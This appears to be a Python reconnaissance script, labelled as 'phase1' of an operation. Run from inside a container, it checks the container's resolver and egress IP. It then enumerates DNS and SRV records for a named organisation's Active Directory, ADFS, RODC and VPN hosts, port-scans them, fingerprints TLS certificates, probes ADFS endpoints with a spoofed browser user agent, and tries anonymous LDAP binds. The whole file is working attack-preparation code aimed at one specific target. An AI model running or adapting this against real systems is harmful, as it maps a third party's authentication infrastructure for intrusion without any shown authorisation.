#!/usr/bin/env python3
# i31904 phase1: thumbor.wb container egress -> SVS AD edge hosts DNS + TCP/TLS/ADFS/LDAP fingerprint
import socket, struct, ssl, time, subprocess, hashlib

T0 = time.time()
def left():
    return 250 - (time.time() - T0)

def out(*a):
    print(*a, flush=True)

# 1) container identity / resolv
try:
    out('RESOLV', open('/etc/resolv.conf').read().replace('\n', ' ')[:160])
except Exception as e:
    out('RESOLV_ERR', repr(e)[:60])
try:
    r = subprocess.run(['hostname', '-I'], capture_output=True, timeout=5)
    out('HOSTIP', r.stdout.decode(errors='replace').strip()[:80])
except Exception as e:
    out('HOSTIP_ERR', repr(e)[:60])
try:
    r = subprocess.run(['curl', '-sS', '-m', '8', 'https://api.ipify.org'], capture_output=True, timeout=12)
    out('EGRESS_IP', r.stdout.decode(errors='replace').strip()[:60], 'rc=%d' % r.returncode)
except Exception as e:
    out('EGRESS_ERR', repr(e)[:80])

# 2) DNS helpers
def _qname(name):
    return b''.join(bytes([len(x)]) + x.encode() for x in name.strip('.').split('.')) + b'\x00'

def _skip(d, off):
    while True:
        l = d[off]
        if l == 0:
            return off + 1
        if l & 0xC0 == 0xC0:
            return off + 2
        off += l + 1

def dnsq(server, name, qtype=1, timeout=3):
    pkt = struct.pack('>HHHHHH', 0x3194, 0x0100, 1, 0, 0, 0) + _qname(name) + struct.pack('>HH', qtype, 1)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    try:
        s.sendto(pkt, (server, 53))
        d, _ = s.recvfrom(4096)
        flags = struct.unpack('>H', d[2:4])[0]
        rcode = flags & 0xF
        qd, an, ns = struct.unpack('>HHH', d[4:10])
        off = 12
        for _ in range(qd):
            off = _skip(d, off) + 4
        outv = []
        for _ in range(an):
            off = _skip(d, off)
            t, cl, ttl, rl = struct.unpack('>HHIH', d[off:off+10])
            off += 10
            rdata = d[off:off+rl]
            off += rl
            if t == 1 and rl == 4:
                outv.append('A=%d.%d.%d.%d' % tuple(rdata))
            elif t == 5:
                outv.append('CNAME')
            elif t == 28 and rl == 16:
                outv.append('AAAA')
            elif t == 33 and rl >= 7:
                pri, w, pt = struct.unpack('>HHH', rdata[:6])
                o = 6
                labels = []
                while o < rl and rdata[o] != 0:
                    ln = rdata[o]
                    labels.append(rdata[o+1:o+1+ln].decode('latin1'))
                    o += 1 + ln
                outv.append('SRV=%d/%d/%d/%s' % (pri, w, pt, '.'.join(labels)))
            elif t == 16:
                outv.append('TXT')
            elif t == 12:
                o = 0
                labels = []
                while o < rl and rdata[o] != 0:
                    ln = rdata[o]
                    labels.append(rdata[o+1:o+1+ln].decode('latin1'))
                    o += 1 + ln
                outv.append('PTR=%s' % '.'.join(labels))
            elif t == 2:
                outv.append('NS')
            elif t == 6:
                outv.append('SOA')
            else:
                outv.append('T%d' % t)
        return 'rc=%d an=%d %s' % (rcode, an, ','.join(outv)[:130])
    except Exception as e:
        return 'ERR %r' % (e,)
    finally:
        s.close()

NAMES = ['rodc.storedvalue.com', 'batrodc.storedvalue.com', 'adfs.storedvalue.com',
         'adfs-dev.storedvalue.com', 'adfs2.storedvalue.com', 'sts.storedvalue.com',
         'fs.storedvalue.com', 'ad.storedvalue.com', 'dc.storedvalue.com',
         'adfs.corp.storedvalue.com', 'adfs.ad.storedvalue.com',
         'autodiscover.storedvalue.com', 'ravpn1.storedvalue.com']
for sv in ('127.0.0.11', '10.32.0.2'):
    for n in NAMES[:8]:
        out('DNS|%s|%s|%s' % (sv, n, dnsq(sv, n, 1)))
    for n in ['_ldap._tcp.storedvalue.com', '_kerberos._tcp.storedvalue.com',
              '_ldap._tcp.dc._msdcs.storedvalue.com']:
        out('DNS|%s|%s|SRV|%s' % (sv, n, dnsq(sv, n, 33)))
out('DNS|10.32.0.2|PTR65.82.130.249|%s' % dnsq('10.32.0.2', '249.130.82.65.in-addr.arpa', 12))

# DoH via curl (container egress 443)
for n in ['adfs.storedvalue.com', 'batrodc.storedvalue.com']:
    try:
        u = 'https://cloudflare-dns.com/dns-query?name=%s&type=A' % n
        r = subprocess.run(['curl', '-sS', '-m', '8', '-H', 'accept: application/dns-json', u],
                           capture_output=True, timeout=12)
        out('DOH|%s|%s' % (n, r.stdout.decode(errors='replace')[:160].replace('\n', ' ')))
    except Exception as e:
        out('DOH|%s|ERR %r' % (n, str(e)[:50]))

# getaddrinfo
RESOLVED = {}
for n in NAMES:
    try:
        ips = sorted(set(a[4][0] for a in socket.getaddrinfo(n, 389, socket.AF_INET)))
        RESOLVED[n] = ips
        out('GAI|%s|%s' % (n, ','.join(ips)[:80]))
    except Exception as e:
        out('GAI|%s|ERR %s' % (n, str(e)[:36]))

TARGET_IPS = sorted(set(['65.82.130.249'] + [ip for v in RESOLVED.values() for ip in v]))
out('TARGET_IPS', ','.join(TARGET_IPS)[:200])

# 3) TCP probe
def tcp(ip, port, timeout=2):
    s = socket.socket()
    s.settimeout(timeout)
    t = time.time()
    r = s.connect_ex((ip, port))
    dt = int((time.time() - t) * 1000)
    s.close()
    return r, dt

PORTS = [80, 443, 389, 636, 88, 3268, 3269, 53, 445, 5985, 9389, 3389, 22, 25, 587, 444, 10443, 8443]
OPEN = {}
for ip in TARGET_IPS:
    res = []
    for p in PORTS:
        r, dt = tcp(ip, p)
        res.append('%d=%s(%d)' % (p, 'OK' if r == 0 else r, dt))
        if r == 0:
            OPEN.setdefault(ip, []).append(p)
    out('TCP|%s|%s' % (ip, ' '.join(res)[:400]))

# baseline
for ip, p in [('1.1.1.1', 443), ('65.82.130.249', 443), ('65.82.130.249', 80)]:
    r, dt = tcp(ip, p, 4)
    out('BASE|%s:%d|r=%s|%dms' % (ip, p, r, dt))

# 4) HTTP / TLS probes (gated on open ports)
def http_raw(ip, port, host, path='/', timeout=6, tls=False):
    try:
        s = socket.socket()
        s.settimeout(timeout)
        s.connect((ip, port))
        ci = ''
        if tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s, server_hostname=host)
            der = s.getpeercert(binary_form=True)
            ci = 'cert=%s/len=%d' % (hashlib.sha256(der).hexdigest()[:12], len(der) if der else 0)
        req = ('GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n'
               'Accept: */*\r\nConnection: close\r\n\r\n' % (path, host))
        s.sendall(req.encode())
        data = b''
        while len(data) < 1200:
            try:
                c = s.recv(1200 - len(data))
            except socket.timeout:
                break
            if not c:
                break
            data += c
        try:
            s.close()
        except Exception:
            pass
        if not data:
            return 'rlen=0 %s' % ci
        head = data.decode('latin1', 'replace').replace('\r', '').replace('\n', ' | ')[:330]
        return 'rlen=%d %s :: %s' % (len(data), ci, head)
    except Exception as e:
        return 'ERR %r' % (e,)

for ip, ports in OPEN.items():
    if left() < 30:
        break
    for port, tls in [(80, False), (443, True)]:
        if port not in ports:
            continue
        for host in ['rodc.storedvalue.com', 'adfs.storedvalue.com', 'batrodc.storedvalue.com', 'storedvalue.com']:
            if left() < 20:
                break
            out('HTTP|%s:%d|%s|/|%s' % (ip, port, host, http_raw(ip, port, host, '/', 6, tls)))
    if 443 in ports:
        for host in ['adfs.storedvalue.com', 'rodc.storedvalue.com']:
            for path in ['/adfs/ls/IdpInitiatedSignon.aspx', '/FederationMetadata/2007-06/FederationMetadata.xml']:
                if left() < 15:
                    break
                out('ADFS|%s|%s|%s' % (host, path, http_raw(ip, 443, host, path, 6, True)[:280]))

# 5) LDAP anonymous rootDSE bind
def ldap_probe(ip, port, timeout=4):
    msg = bytes.fromhex('300c020101600702010304008000')
    try:
        s = socket.socket()
        s.settimeout(timeout)
        s.connect((ip, port))
        s.sendall(msg)
        d = s.recv(512)
        s.close()
        return 'len=%d hex=%s' % (len(d), d.hex()[:180])
    except Exception as e:
        return 'ERR %r' % (e,)

for ip, ports in OPEN.items():
    for p in (389, 3268):
        if p in ports:
            out('LDAP|%s:%d|%s' % (ip, p, ldap_probe(ip, p)))

out('DONE', int(time.time() - T0))
